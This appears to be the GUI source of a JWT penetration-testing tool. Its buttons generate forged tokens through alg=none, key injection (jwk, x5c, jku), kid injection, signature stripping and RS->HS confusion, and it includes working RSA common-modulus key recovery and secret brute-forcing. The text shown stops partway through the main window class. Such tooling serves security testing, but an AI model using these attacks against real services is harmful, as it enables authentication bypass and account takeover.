"""PyJWTInspector — 图形化 JWT 安全检测工具.

布局:
- 左侧: JWT Token 输入 + 漏洞输出
- 中间: 算法下拉、动作按钮 (解码 / 编码 / 校验)、各种漏洞检测按钮
- 右侧: Header / Payload / Verify / Secret 编辑区
- 底部: 字典爆破模块
"""

from __future__ import annotations

import json
import os
import sys
import threading
import time
from typing import List, Optional, Tuple

from PyQt6.QtCore import Qt, QThread, pyqtSignal, QTimer
from PyQt6.QtGui import QAction, QFont, QGuiApplication, QKeySequence, QShortcut
from PyQt6.QtWidgets import QStyledItemDelegate
from PyQt6.QtWidgets import (
    QAbstractItemView,
    QApplication,
    QComboBox,
    QFileDialog,
    QFrame,
    QGridLayout,
    QGroupBox,
    QHBoxLayout,
    QHeaderView,
    QInputDialog,
    QLabel,
    QMainWindow,
    QMessageBox,
    QProgressBar,
    QPushButton,
    QPlainTextEdit,
    QScrollArea,
    QSizePolicy,
    QSplitter,
    QStatusBar,
    QTableWidget,
    QTableWidgetItem,
    QTextEdit,
    QVBoxLayout,
    QWidget,
)

from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicNumbers

import cracker
import jwt_codec
import vulns


APP_TITLE = "PyJWTInspector — JWT 安全检测工具"
SUPPORTED_ALGS = list(jwt_codec.SUPPORTED_ALGS)
SECRET_MODES = ["UTF-8", "Base64", "Hex", "MD5", "16MD5", "ALL"]

# 兼容 PyInstaller 打包: 在 exe 环境下使用 exe 所在目录，否则使用脚本目录
if getattr(sys, 'frozen', False):
    # 运行在打包的 exe 中
    PROJECT_DIR = os.path.dirname(sys.executable)
else:
    # 运行在 Python 脚本中
    PROJECT_DIR = os.path.dirname(os.path.abspath(__file__))

DEFAULT_DICT_DIR = os.path.join(PROJECT_DIR, "password")
DEFAULT_DICT = os.path.join(DEFAULT_DICT_DIR, "password20357.txt")


# ====================================================================
#                  QComboBox 自定义渲染: 只显示文件名
# ====================================================================

class _FilenameOnlyDelegate(QStyledItemDelegate):
    """让 QComboBox 的下拉项只显示文件名, itemData / setCurrentText 仍是完整路径."""

    def displayText(self, value, locale):
        """重写 displayText 方法，避免在 paint 中修改 model 触发重绘循环."""
        text = str(value) if value else ""
        if not text:
            return "(内置弱口令)"
        return os.path.basename(text)


# ====================================================================
#                       异步爆破 Worker
# ====================================================================

class CrackWorker(QThread):
    """在子线程中跑字典爆破, 通过信号回传进度/结果."""

    progress = pyqtSignal(int, int, str)        # current, total, candidate
    finished_ok = pyqtSignal(object)             # CrackResult

    def __init__(self, token: str, cfg: cracker.CrackConfig) -> None:
        super().__init__()
        self.token = token
        self.cfg = cfg
        self._stop = False

    def stop(self) -> None:
        self._stop = True

    def run(self) -> None:
        def cb(cur: int, total: int, candidate: str) -> None:
            self.progress.emit(cur, total, candidate)

        def stop_flag() -> bool:
            return self._stop

        result = cracker.crack_token(self.token, self.cfg, cb, stop_flag)
        self.finished_ok.emit(result)


# ====================================================================
#                       异步共模攻击 Worker
# ====================================================================

class CommonModulusWorker(QThread):
    """在子线程中跑 RSA 共模攻击, 主窗口不冻结.

    优先用 gmpy2 加速版 (支持 e=65537, 30-60 秒).
    不可用时退回纯 Python (生产大小 e=65537 要等十几分钟, 只试小 e).
    """

    progress = pyqtSignal(int, int, str)        # current e, total e, label
    finished_ok = pyqtSignal(object)             # List[Dict] (candidates)
    failed = pyqtSignal(str)                     # error message
    slow_path = pyqtSignal()                     # 进入无加速慢速路径, 提示用户

    def __init__(self, token1: str, token2: str) -> None:
        super().__init__()
        self.token1 = token1
        self.token2 = token2
        self._stop = False

    def stop(self) -> None:
        self._stop = True

    def run(self) -> None:
        try:
            # 1) 先试 gmpy2 加速版本 (30-60秒支持 e=65537)
            try:
                from vulns_optimized import common_modulus_fast, HAS_GMPY2
                if HAS_GMPY2:
                    self.progress.emit(5, 100, "✅ 使用 gmpy2 加速版本 (支持 e=65537, 约30-60秒) ...")
                    es = [3, 5, 17, 65537]
                else:
                    self.progress.emit(5, 100, "⚠️ 未安装 gmpy2，仅尝试小 e 值 (推荐: pip install gmpy2)")
                    es = [3, 5, 17]

                def _prog(cur, total, msg):
                    if not self._stop:
                        # 转换进度到 0-100
                        progress = int((cur / total) * 90) + 10 if total > 0 else 10
                        self.progress.emit(progress, 100, msg)

                candidates = common_modulus_fast(self.token1, self.token2, e_values=tuple(es),
                                       progress_callback=_prog)
                if candidates:
                    self.progress.emit(100, 100, "✅ 共模攻击成功！")
                    self.finished_ok.emit(candidates)
                    return
            except ImportError:
                # 优化版本不可用，继续降级
                pass
            except Exception as e:
                # gmpy2 版本出错，继续降级
                self.progress.emit(5, 100, f"gmpy2 版本出错: {str(e)}, 降级到纯 Python...")

            # 2) 纯 Python fallback (最慢)
            self.slow_path.emit()
            es = [3, 5, 17]
            candidates = []
            for idx, e in enumerate(es, 1):
                if self._stop:
                    return
                progress = int((idx / len(es)) * 90) + 10
                self.progress.emit(progress, 100,
                                   f"纯 Python 兜底: 尝试 e={e} (跳过 e=65537) ...")
                one_cand = self._try_one_e(e)
                if one_cand:
                    candidates.extend(one_cand)
                    self.finished_ok.emit(candidates)
                    return

            if not candidates:
                self.finished_ok.emit([])
        except Exception as exc:
            self.failed.emit(str(exc))

    def _try_one_e(self, e: int):
        """对单个 e 跑一次共模恢复. 直接搬 common_modulus_candidates 的内部逻辑以便中断."""
        import hashlib as _h
        from math import gcd as _gcd
        from cryptography.hazmat.primitives.asymmetric import rsa as _rsa
        from cryptography.hazmat.primitives.asymmetric import padding as _pad
        from cryptography.hazmat.primitives import hashes as _hh, serialization as _ser
        from jwt_codec import _b64url_decode as _b64dec
        from vulns import _emsa_pkcs1v15_sha256 as _emsa, _split as _sp

        _SMALL_PRIMES = (2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47)

        h1, p1, s1 = _sp(self.token1)
        h2, p2, s2 = _sp(self.token2)
        msg1 = (h1 + "." + p1).encode("ascii")
        msg2 = (h2 + "." + p2).encode("ascii")
        sig1 = _b64dec(s1); sig2 = _b64dec(s2)
        if len(sig1) != len(sig2):
            return []
        k = len(sig1)
        em1 = _emsa(_h.sha256(msg1).digest(), k)
        em2 = _emsa(_h.sha256(msg2).digest(), k)
        if em1 is None or em2 is None:
            return []
        s1_int = int.from_bytes(sig1, "big"); s2_int = int.from_bytes(sig2, "big")
        em1_int = int.from_bytes(em1, "big"); em2_int = int.from_bytes(em2, "big")
        n = _gcd(s1_int ** e - em1_int, s2_int ** e - em2_int)
        if n <= 1:
            return []
        out = []
        for _ in range(64):
            if self._stop:
                return []
            try:
                cand = _rsa.RSAPublicNumbers(e, n).public_key()
                cand.verify(sig1, msg1, _pad.PKCS1v15(), _hh.SHA256())
                pem = cand.public_bytes(_ser.Encoding.PEM,
                                         _ser.PublicFormat.SubjectPublicKeyInfo).decode()
                out.append({"pem": pem, "e": e, "bits": n.bit_length()})
                break
            except Exception:
                divided = False
                for p in _SMALL_PRIMES:
                    if n % p == 0:
                        n //= p
                        divided = True
                        break
                if not divided:
                    break
        return out


# ====================================================================
#                            主窗口
# ====================================================================

class MainWindow(QMainWindow):
    def __init__(self) -> None:
        super().__init__()
        self.setWindowTitle(APP_TITLE)
        self.resize(1100, 720)               # 默认宽度从 1400 → 1100, 高度 900 → 720
        self.setMinimumSize(820, 560)
        self._worker: Optional[CrackWorker] = None
        self._last_results: list[vulns.VulnResult] = []

        central = QWidget()
        self.setCentralWidget(central)
        outer = QVBoxLayout(central)
        outer.setContentsMargins(4, 4, 4, 4) # 6 → 4
        outer.setSpacing(3)                  # 6 → 3

        # 上半部分: 左右分栏 (变窄后比例 4:2:3 更合理)
        top_split = QSplitter(Qt.Orientation.Horizontal)
        top_split.addWidget(self._build_left_panel())
        top_split.addWidget(self._build_center_panel())
        top_split.addWidget(self._build_right_panel())
        top_split.setSizes([360, 220, 460])    # 显式初始宽度
        top_split.setStretchFactor(0, 3)
        top_split.setStretchFactor(1, 1)        # 中间按钮列压缩
        top_split.setStretchFactor(2, 4)
        outer.addWidget(top_split, 1)

        # 下半部分: 爆破模块
        outer.addWidget(self._build_crack_panel())

        self.setStatusBar(QStatusBar())
        self.statusBar().showMessage("就绪")

    # ----------------------------------------------------------------
    #                          左面板
    # ----------------------------------------------------------------
    def _build_left_panel(self) -> QWidget:
        box = QGroupBox("Token / 漏洞输出")
        box.setFlat(True)  # 去掉厚边框
        layout = QVBoxLayout(box)
        layout.setContentsMargins(4, 4, 4, 4)
        layout.setSpacing(3)

        layout.addWidget(QLabel("Token:"))
        self.token_edit = QPlainTextEdit()
        self.token_edit.setPlaceholderText("粘贴 JWT ...")
        self.token_edit.setFont(QFont("Consolas", 9))   # 10 → 9
        self.token_edit.setMaximumHeight(80)             # 不再无限拉伸
        layout.addWidget(self.token_edit)

        vuln_bar = QHBoxLayout()
        vuln_bar.setSpacing(3)
        self.btn_copy_to_input = QPushButton("复制到输入↑")
        self.btn_copy_to_input.clicked.connect(self._copy_output_to_input)
        vuln_bar.addWidget(self.btn_copy_to_input)

        self.btn_copy_output = QPushButton("复制输出")
        self.btn_copy_output.setToolTip("复制所有 Token 到剪贴板，每行一个")
        self.btn_copy_output.clicked.connect(self._copy_output)
        vuln_bar.addWidget(self.btn_copy_output)

        self.btn_clear_output = QPushButton("清空输出")
        self.btn_clear_output.clicked.connect(self._clear_output)
        vuln_bar.addWidget(self.btn_clear_output)
        vuln_bar.addStretch(1)
        layout.addLayout(vuln_bar)

        layout.addWidget(QLabel("漏洞输出 (点击任一行复制 Token):"))
        self.vuln_output = QTableWidget(0, 3)
        self.vuln_output.setHorizontalHeaderLabels(
            ["类型 / 漏洞", "生成的 Token", "备注"]
        )
        self.vuln_output.verticalHeader().setVisible(False)
        self.vuln_output.setEditTriggers(QAbstractItemView.EditTrigger.NoEditTriggers)
        self.vuln_output.setSelectionBehavior(QAbstractItemView.SelectionBehavior.SelectRows)
        self.vuln_output.setSelectionMode(QAbstractItemView.SelectionMode.SingleSelection)
        self.vuln_output.setShowGrid(False)
        self.vuln_output.setAlternatingRowColors(True)
        self.vuln_output.setFont(QFont("Consolas", 8))
        self.vuln_output.setWordWrap(False)                 # 关键: 不换行, 单行截断
        # 现代扁平化样式 (QSS): 圆角 header / 选中行高亮 / 边框更柔和
        self.vuln_output.setStyleSheet("""
            QTableWidget {
                background: #ffffff;
                alternate-background-color: #f7f9fc;
                border: 1px solid #e0e3e8;
                border-radius: 6px;
                gridline-color: #eef0f4;
                selection-background-color: #d6e4ff;
                selection-color: #1a1a1a;
            }
            QHeaderView::section {
                background: #f0f2f5;
                color: #2c3e50;
                padding: 6px 8px;
                border: none;
                border-right: 1px solid #e0e3e8;
                border-bottom: 1px solid #d0d4d9;
                font-weight: 600;
            }
            QHeaderView::section:last { border-right: none; }
            QTableWidget::item {
                padding: 4px 8px;
                border-bottom: 1px solid #f1f3f5;
            }
            QTableWidget::item:selected {
                background: #d6e4ff;
                color: #1a1a1a;
            }
        """)
        # 列宽策略: 类型 140px 固定 / Token 自适应 / 备注 140px 固定
        hdr = self.vuln_output.horizontalHeader()
        hdr.setSectionResizeMode(0, QHeaderView.ResizeMode.Fixed)
        hdr.setSectionResizeMode(1, QHeaderView.ResizeMode.Stretch)
        hdr.setSectionResizeMode(2, QHeaderView.ResizeMode.Fixed)
        hdr.resizeSection(0, 100)
        hdr.resizeSection(2, 100)
        hdr.setStretchLastSection(False)
        hdr.setDefaultAlignment(Qt.AlignmentFlag.AlignCenter)
        # 整行高度自适应字体
        self.vuln_output.verticalHeader().setDefaultSectionSize(22)
        self.vuln_output.verticalHeader().setSectionResizeMode(QHeaderView.ResizeMode.Fixed)
        # 点击任一行 → 复制该行的 Token (第 2 列) 到剪贴板
        self.vuln_output.cellClicked.connect(self._on_vuln_row_clicked)
        layout.addWidget(self.vuln_output, 2)
        return box

    # ----------------------------------------------------------------
    #                          中间控制面板
    # ----------------------------------------------------------------
    def _build_center_panel(self) -> QWidget:
        box = QGroupBox("操作 / 漏洞")
        box.setFlat(True)
        layout = QVBoxLayout(box)
        layout.setContentsMargins(4, 4, 4, 4)
        layout.setSpacing(2)

        # 算法下拉
        layout.addWidget(QLabel("算法:"))
        self.alg_combo = QComboBox()
        self.alg_combo.addItems(SUPPORTED_ALGS)
        self.alg_combo.setCurrentText("HS256")
        layout.addWidget(self.alg_combo)

        # 动作按钮 (更紧凑)
        action_row = QHBoxLayout()
        action_row.setSpacing(2)
        self.btn_decode = QPushButton("=> 解码")
        self.btn_encode = QPushButton("<= 编码")
        self.btn_verify = QPushButton("校验")
        for btn in (self.btn_decode, self.btn_encode, self.btn_verify):
            btn.setMinimumHeight(26)
        self.btn_decode.clicked.connect(self._action_decode)
        self.btn_encode.clicked.connect(self._action_encode)
        self.btn_verify.clicked.connect(self._action_verify)
        for btn in (self.btn_decode, self.btn_encode, self.btn_verify):
            action_row.addWidget(btn)
        layout.addLayout(action_row)

        layout.addWidget(self._hline())

        # 漏洞检测按钮 — 用滚动区收纳, 避免按钮过高; 分两组: 一键 / 手动
        vuln_scroll = QWidget()
        vuln_layout = QVBoxLayout(vuln_scroll)
        vuln_layout.setContentsMargins(0, 0, 0, 0)
        vuln_layout.setSpacing(2)

        one_click_buttons = [
            ("alg=none (CVE-2015-9235)",
             "alg=none (CVE-2015-9235): 将 header.alg 改为 none/None/NoNe/NONE 四种变体, 利用服务端不校验签名的漏洞绕过身份验证。Header 取右侧编辑器当前内容。",
             self._vuln_alg_none),
            ("未验证签名 (NoVerify)",
             "未验证签名: 保留原 signature, Header/Payload 使用右侧编辑器当前内容 (先解码、改成目标值如 sub=admin, 再点本按钮), 测试后端是否真的在校验签名。",
             self._vuln_no_verify),
            ("只改 Payload (无密钥)",
             "只改 Payload: 不知道密钥时, 用右侧 Payload 编辑器当前内容替换中间段, 签名保持原样 — 用于探测后端签名校验逻辑是否严格。",
             self._vuln_payload_only),
            ("alg=none+自定义组合",
             "alg=none + 右侧 Payload 编辑器当前内容 (原样使用, 不再偷偷注入默认字段) + 空签名 一键组合: 先在右侧 Payload 编辑器修改 JSON (如 sub=admin), 然后点此按钮生成攻击 Token。",
             self._vuln_none_admin_combo),
            ("JWKS (CVE-2018-0114)",
             "jwk header 注入 (CVE-2018-0114): 在 header.jwk 里塞入攻击者自己的 RSA 公钥并自签, 保留原 header 字段。",
             self._vuln_jwks),
            ("x5c / x5t 注入",
             "x5c / x5t / x5t#S256 / x5a 注入: 在 header 里塞入自签证书链或证书指纹, 诱导后端用攻击者公钥验证。",
             self._vuln_x5ct),
            ("Psychic Sig (CVE-2022-21449)",
             "Psychic Signatures (CVE-2022-21449): 利用 Java 15-17 ECDSA 实现缺陷, ES256 签名全 0 即可通过校验。",
             self._vuln_psychic),
            ("空签名 (CVE-2020-28042)",
             "空签名 (CVE-2020-28042): 签名段留空, 部分 JWT 库仍会解析并放行 (Node.js jsonwebtoken 老版本行为)。",
             self._vuln_null_sig),
            ("kid 注入 (SQLi/路径/命令)",
             "kid 注入: 把 kid 当文件路径读 / SQL 查询 key / 命令注入。其中 '路径遍历 (/dev/null)' 行配合空密钥签名 — 对接空密钥型服务端 (kid 解析到的文件内容即为 HMAC 密钥)。",
             self._vuln_kid),
            ("Claim 滥用 (exp/nbf/iat)",
             "时间 Claim 滥用: 篡改 exp (过期) / nbf (生效时间) / iat (签发时间), 测试后端是否严格校验时间窗口。",
             self._vuln_claim),
            ("Header 提示",
             "Header 非标准字段提示: 扫描 header 里是否有 KID/JKU/JWK/X5U 等额外字段, 它们往往是注入入口。",
             self._vuln_header_hints),
            ("✨ 一键全检测",
             "一键全检测: 一次性执行所有免输入漏洞生成器 (均使用右侧 Header/Payload 编辑器当前内容), 一次得到所有攻击 Token, 适合 Intruder 批量重放。",
             self._vuln_run_all),
        ]
        manual_buttons = [
            ("RS->HS 混淆 (需公钥)",
             "算法混淆 (CVE-2016-10555): 先在右侧 Secret 框提供公钥 — 支持直接粘贴 JWK JSON (从 jwks.json 复制), 或 PEM 文本/文件路径; 然后用公钥字节作为 HMAC 密钥重签 HS256。",
             self._vuln_rs_hs),
            ("共模攻击 (需2个token)",
             "无暴露公钥的算法混淆: RSA 共模攻击 — 同一私钥签发的两个 RS256 token, 从中恢复公钥并自动填入 Secret, 再点 'RS->HS 混淆'。原理: gcd(s1^e-EM1, s2^e-EM2)。",
             self._vuln_common_modulus),
            ("jku 注入 (需托管URL)",
             "jku 远端密钥注入: 一键生成攻击者密钥对并重签, 同时产出要托管到你控制服务器的 JWKS (自动复制到剪贴板), header.kid 已与 JWKS 对齐。",
             self._vuln_jku),
        ]

        lbl1 = QLabel("一键生成 (无需输入):")
        lbl1.setStyleSheet("font-weight: 600;")
        vuln_layout.addWidget(lbl1)
        for title, tip, slot in one_click_buttons:
            btn = QPushButton(title)
            btn.setMinimumHeight(24)
            btn.setToolTip(tip)
            btn.clicked.connect(slot)
            vuln_layout.addWidget(btn)

        vuln_layout.addWidget(self._hline())
        lbl2 = QLabel("手动攻击 (需输入):")
        lbl2.setStyleSheet("font-weight: 600;")
        vuln_layout.addWidget(lbl2)
        for title, tip, slot in manual_buttons:
            btn = QPushButton(title)
            btn.setMinimumHeight(24)
            btn.setToolTip(tip)
            btn.clicked.connect(slot)
            vuln_layout.addWidget(btn)
        vuln_layout.addStretch(1)

        scroll = QScrollArea()
        scroll.setWidget(vuln_scroll)
        scroll.setWidgetResizable(True)
        scroll.setFrameShape(QFrame.Shape.NoFrame)
        layout.addWidget(scroll, 1)

        return box

    # ----------------------------------------------------------------
    #                          右面板
    # ----------------------------------------------------------------
    def _build_right_panel(self) -> QWidget:
        box = QGroupBox("Header / Payload / Secret")
        box.setFlat(True)
        layout = QVBoxLayout(box)
        layout.setContentsMargins(4, 4, 4, 4)
        layout.setSpacing(3)

        # Header
        layout.addWidget(QLabel("Header:"))
        self.header_edit = QPlainTextEdit()
        self.header_edit.setPlaceholderText('{"alg":"HS256","typ":"JWT"}')
        self.header_edit.setFont(QFont("Consolas", 9))   # 10 → 9
        self.header_edit.setMaximumHeight(90)             # 140 → 90
        layout.addWidget(self.header_edit)

        # Payload
        layout.addWidget(QLabel("Payload:"))
        self.payload_edit = QPlainTextEdit()
        self.payload_edit.setPlaceholderText('{"sub":"1234","role":"user"}')
        self.payload_edit.setFont(QFont("Consolas", 9))   # 10 → 9
        layout.addWidget(self.payload_edit, 2)

        # Verify / Signature
        layout.addWidget(QLabel("Verify:"))
        self.verify_edit = QPlainTextEdit()
        self.verify_edit.setReadOnly(True)
        self.verify_edit.setPlaceholderText("签名值 / 校验结果")
        self.verify_edit.setFont(QFont("Consolas", 9))   # 10 → 9
        self.verify_edit.setMaximumHeight(70)            # 120 → 70
        layout.addWidget(self.verify_edit)

        # Secret (多行: 可直接粘贴 PEM / jwks.json 的 JWK JSON)
        layout.addWidget(QLabel("Secret (密钥 / 公钥):"))
        self.secret_edit = QPlainTextEdit()
        self.secret_edit.setPlaceholderText(
            "HMAC 密钥 | PEM 公钥文本 | jwks.json 的 JWK JSON | PEM 文件路径")
        self.secret_edit.setFont(QFont("Consolas", 9))
        self.secret_edit.setMaximumHeight(70)
        layout.addWidget(self.secret_edit)

        sec_row = QHBoxLayout()
        sec_row.setSpacing(3)
        sec_row.addWidget(QLabel("编码:"))
        self.secret_mode = QComboBox()
        self.secret_mode.addItems(SECRET_MODES)
        sec_row.addWidget(self.secret_mode)

        self.btn_load_pem = QPushButton("导入 PEM 文件")
        self.btn_load_pem.clicked.connect(self._load_pem)
        sec_row.addWidget(self.btn_load_pem)
        sec_row.addStretch(1)
        layout.addLayout(sec_row)

        return box

    # ----------------------------------------------------------------
    #                          底部爆破面板
    # ----------------------------------------------------------------
    def _build_crack_panel(self) -> QWidget:
        box = QGroupBox("字典爆破")
        box.setFlat(True)
        layout = QHBoxLayout(box)
        layout.setContentsMargins(4, 4, 4, 4)
        layout.setSpacing(3)

        # 字典行 (下拉框, 自动加载 password/ 目录)
        dict_col = QVBoxLayout()
        dict_col.setSpacing(2)
        dict_row = QHBoxLayout()
        dict_row.setSpacing(3)
        dict_row.addWidget(QLabel("字典:"))
        self.dict_combo = QComboBox()
        self.dict_combo.setEditable(True)               # 允许输入自定义路径
        self.dict_combo.setInsertPolicy(QComboBox.InsertPolicy.NoInsert)
        self.dict_combo.setToolTip("下拉选择 password/ 目录下的字典, 也可直接输入其他路径")
        self.dict_combo.addItem("")                    #  第 0 项: 空 = 使用内置弱口令
        # 用自定义 view 让下拉框只显示文件名 (itemData 保留完整路径)
        self.dict_combo.setItemDelegate(_FilenameOnlyDelegate(self.dict_combo))
        self.dict_combo.setMaxVisibleItems(8)           # 不要太长
        self.dict_combo.setMaximumWidth(220)            # 缩小输入框
        self.dict_combo.setSizeAdjustPolicy(QComboBox.SizeAdjustPolicy.AdjustToMinimumContentsLengthWithIcon)
        self.dict_combo.setMinimumContentsLength(14)
        self._refresh_dict_combo()
        # 默认选 wordlist.txt (若存在)
        if os.path.exists(DEFAULT_DICT):
            self.dict_combo.setCurrentText(DEFAULT_DICT)
        dict_row.addWidget(self.dict_combo, 0)  # 不再 stretch, 让它保持紧凑
        dict_row.addStretch(1)

        self.btn_refresh_dict = QPushButton("刷新")
        self.btn_refresh_dict.setToolTip("重新扫描 password/ 目录")
        self.btn_refresh_dict.clicked.connect(self._refresh_dict_combo)
        dict_row.addWidget(self.btn_refresh_dict)

        self.btn_pick_dict = QPushButton("...")
        self.btn_pick_dict.setToolTip("手动选择其他目录的字典文件")
        self.btn_pick_dict.clicked.connect(self._pick_dict)
        dict_row.addWidget(self.btn_pick_dict)

        self.btn_load_dict_to_fuzz = QPushButton("生成")
        self.btn_load_dict_to_fuzz.clicked.connect(self._gen_char_dict)
        dict_row.addWidget(self.btn_load_dict_to_fuzz)
        dict_col.addLayout(dict_row)

        opt_row = QHBoxLayout()
        opt_row.setSpacing(3)
        opt_row.addWidget(QLabel("编码:"))
        self.crack_mode = QComboBox()
        self.crack_mode.addItems(SECRET_MODES)
        self.crack_mode.setCurrentText("ALL")
        opt_row.addWidget(self.crack_mode)
        opt_row.addStretch(1)
        dict_col.addLayout(opt_row)
        layout.addLayout(dict_col, 3)

        # 按钮列
        btn_col = QVBoxLayout()
        btn_col.setSpacing(2)
        self.btn_crack_start = QPushButton("⚠ 破解")
        self.btn_crack_start.setMinimumHeight(26)
        self.btn_crack_start.clicked.connect(self._start_crack)
        btn_col.addWidget(self.btn_crack_start)
        self.btn_crack_stop = QPushButton("■ 停止")
        self.btn_crack_stop.setMinimumHeight(24)
        self.btn_crack_stop.clicked.connect(self._stop_crack)
        btn_col.addWidget(self.btn_crack_stop)
        self.btn_crack_copy = QPushButton("复制日志")
        self.btn_crack_copy.setMinimumHeight(24)
        self.btn_crack_copy.clicked.connect(self._copy_crack_result)
        btn_col.addWidget(self.btn_crack_copy)
        btn_col.addStretch(1)
        layout.addLayout(btn_col, 1)

        # 进度 + 状态
        status_col = QVBoxLayout()
        status_col.setSpacing(2)
        self.progress_bar = QProgressBar()
        self.progress_bar.setRange(0, 0)
        self.progress_bar.setValue(0)
        self.progress_bar.setMaximumHeight(14)
        status_col.addWidget(self.progress_bar)

        self.crack_status = QPlainTextEdit()
        self.crack_status.setReadOnly(True)
        self.crack_status.setFont(QFont("Consolas", 8))    # 9 → 8
        self.crack_status.setMaximumHeight(70)             # 120 → 70
        status_col.addWidget(self.crack_status, 1)
        layout.addLayout(status_col, 3)

        return box

    # ----------------------------------------------------------------
    #                          辅助
    # ----------------------------------------------------------------
    @staticmethod
    def _hline() -> QFrame:
        line = QFrame()
        line.setFrameShape(QFrame.Shape.HLine)
        line.setFrameShadow(QFrame.Shadow.Sunken)
        return line

    def _current_token(self) -> str:
        """从输入框中提取首个非空行作为待分析 token.

        支持输入框内粘贴多个 token (例如从漏洞输出回填后), 自动取第一个.
        """
        for line in self.token_edit.toPlainText().splitlines():
            line = line.strip()
            if line:
                return line
        return ""

    def _current_alg(self) -> str:
        return self.alg_combo.currentText()

    def _edited_parts(self) -> Optional[Tuple[Optional[dict], Optional[dict]]]:
        """读取右侧 Header / Payload 编辑器的当前内容, 供漏洞生成器使用.

        返回 (header, payload): 编辑器为空的位置返回 None
        (漏洞生成器会回退解析输入框里的原 token);
        内容不是合法 JSON 对象时弹窗提示并返回 None (调用方应中止).

        典型工作流: 解码 → 在右侧修改 (如 sub 改成 admin) → 点漏洞按钮,
        生成的攻击 Token 用的就是修改后的内容.
        """
        header: Optional[dict] = None
        h_text = self.header_edit.toPlainText().strip()
        if h_text:
            try:
                header = json.loads(h_text)
            except Exception as exc:
                QMessageBox.critical(self, "JSON 错误",
                                     f"右侧 Header 编辑器不是合法 JSON: {exc}")
                return None
            if not isinstance(header, dict):
                QMessageBox.critical(self, "JSON 错误", "右侧 Header 编辑器必须是 JSON 对象")
                return None
        payload: Optional[dict] = None
        p_text = self.payload_edit.toPlainText().strip()
        if p_text:
            try:
                payload = json.loads(p_text)
            except Exception as exc:
                QMessageBox.critical(self, "JSON 错误",
                                     f"右侧 Payload 编辑器不是合法 JSON: {exc}")
                return None
            if not isinstance(payload, dict):
                QMessageBox.critical(self, "JSON 错误", "右侧 Payload 编辑器必须是 JSON 对象")
                return None
        return header, payload

    def _secret_bytes_text(self) -> str:
        return self.secret_edit.toPlainText()

    def _parse_key_material(self, text: str) -> Optional[str]:
        """把 Secret 框内容解析为 PEM 公钥文本, 供 RS→HS / RS 校验使用.

        支持三种输入:
        - JWK / JWKS JSON (直接从 jwks.json 复制, 自动转 PEM)
        - PEM 文本 (多行粘贴)
        - PEM 文件路径
        """
        text = text.strip()
        if not text:
            return None
        if os.path.exists(text):
            try:
                with open(text, "r", encoding="utf-8", errors="ignore") as fp:
                    text = fp.read().strip()
            except Exception:
                return None
        if text.startswith("{"):
            try:
                obj = json.loads(text)
                jwk = obj["keys"][0] if isinstance(obj, dict) and "keys" in obj else obj
                n = int.from_bytes(jwt_codec._b64url_decode(jwk["n"]), "big")
                e = int.from_bytes(jwt_codec._b64url_decode(jwk["e"]), "big")
                pem = RSAPublicNumbers(e, n).public_key().public_bytes(
                    serialization.Encoding.PEM,
                    serialization.PublicFormat.SubjectPublicKeyInfo)
                return pem.decode("utf-8")
            except Exception:
                return None
        if "BEGIN" in text and "END" in text:
            return text.rstrip("\n") + "\n"   # 规范为恰好一个结尾换行 (与常见导出一致)
        return None

    def _pem_path(self) -> Optional[str]:
        text = self.secret_edit.toPlainText().strip()
        if not text:
            return None
        if os.path.exists(text):
            return text
        return None

    def _write_tokens(self, results: list[vulns.VulnResult]) -> None:
        """追加写入漏洞输出表格. 不清空已有内容 (累积).

        若要清空, 请点击左下角"清空输出"按钮.
        """
        if not results:
            self.statusBar().showMessage("生成 0 个攻击向量")
            return
        rows = [r for r in results if r and r.token]
        if not rows:
            self.statusBar().showMessage("生成 0 个有效攻击向量")
            return
        # 计算起始行号, 把行追加到末尾
        start_row = self.vuln_output.rowCount()
        new_total = start_row + len(rows)
        self.vuln_output.setRowCount(new_total)
        for offset, r in enumerate(rows):
            row_idx = start_row + offset
            title_item = QTableWidgetItem(r.title)
            title_item.setToolTip(r.description)
            title_item.setTextAlignment(Qt.AlignmentFlag.AlignCenter)
            token_item = QTableWidgetItem(r.token)
            token_item.setToolTip(r.token)               # 悬停看完整 token
            token_item.setTextAlignment(Qt.AlignmentFlag.AlignVCenter | Qt.AlignmentFlag.AlignLeft)
            extra_text = ""
            if r.extra:
                items = []
                for k, v in r.extra.items():
                    if isinstance(v, str) and len(v) > 60:
                        v = v[:60] + "..."
                    items.append(f"{k}={v}")
                extra_text = ", ".join(items)
            extra_item = QTableWidgetItem(extra_text)
            extra_item.setToolTip(extra_text)
            extra_item.setTextAlignment(Qt.AlignmentFlag.AlignCenter)
            self.vuln_output.setItem(row_idx, 0, title_item)
            self.vuln_output.setItem(row_idx, 1, token_item)
            self.vuln_output.setItem(row_idx, 2, extra_item)
        # 累积最近一批到 _last_results (供回填)
        self._last_results = list(self._last_results) + rows
        self.statusBar().showMessage(
            f'追加 {len(rows)} 个攻击向量, 累计 {new_total} 个 (点"清空输出"可重置)'
        )
        # 自动滚动到最后一行
        if new_total > 0:
            self.vuln_output.scrollToBottom()

    def _on_vuln_row_clicked(self, row: int, column: int) -> None:
        """点击表格任一行 → 把该行的 Token (第 2 列) 复制到剪贴板."""
        # 第 1 列(索引1) = Token
        item = self.vuln_output.item(row, 1)
        if not item:
            return
        token = item.text().strip()
        if not token:
            self.statusBar().showMessage("该行无 Token")
            return
        QApplication.clipboard().setText(token)
        # 视觉反馈: 选中该行
        self.vuln_output.selectRow(row)
        self.statusBar().showMessage(f"已复制第 {row+1} 行 Token (len={len(token)})")

    def _copy_output(self) -> None:
        """复制表格中所有 token (一行一个) 到剪贴板."""
        tokens = self._collect_tokens()
        if not tokens:
            self.statusBar().showMessage("漏洞输出为空")
            return
        QApplication.clipboard().setText("\n".join(tokens))
        self.statusBar().showMessage(f"已复制全部 {len(tokens)} 个 token 到剪贴板")

    def _collect_tokens(self) -> List[str]:
        """提取漏洞输出表格中第 2 列的所有 token."""
        out: List[str] = []
        for row in range(self.vuln_output.rowCount()):
            item = self.vuln_output.item(row, 1)
            if item and item.text().strip():
                out.append(item.text().strip())
        return out

    def _clear_output(self) -> None:
        """只清空漏洞输出."""
        self.vuln_output.setRowCount(0)
        self._last_results = []
        self.statusBar().showMessage("漏洞输出已清空")

    def _copy_output_to_input(self) -> None:
        """把漏洞输出表格中的所有 token 全部回填到 Token 输入框 (覆盖)."""
        tokens = self._collect_tokens()
        if not tokens:
            self.statusBar().showMessage("漏洞输出为空, 无可回填的内容")
            return
        self.token_edit.setPlainText("\n".join(tokens))
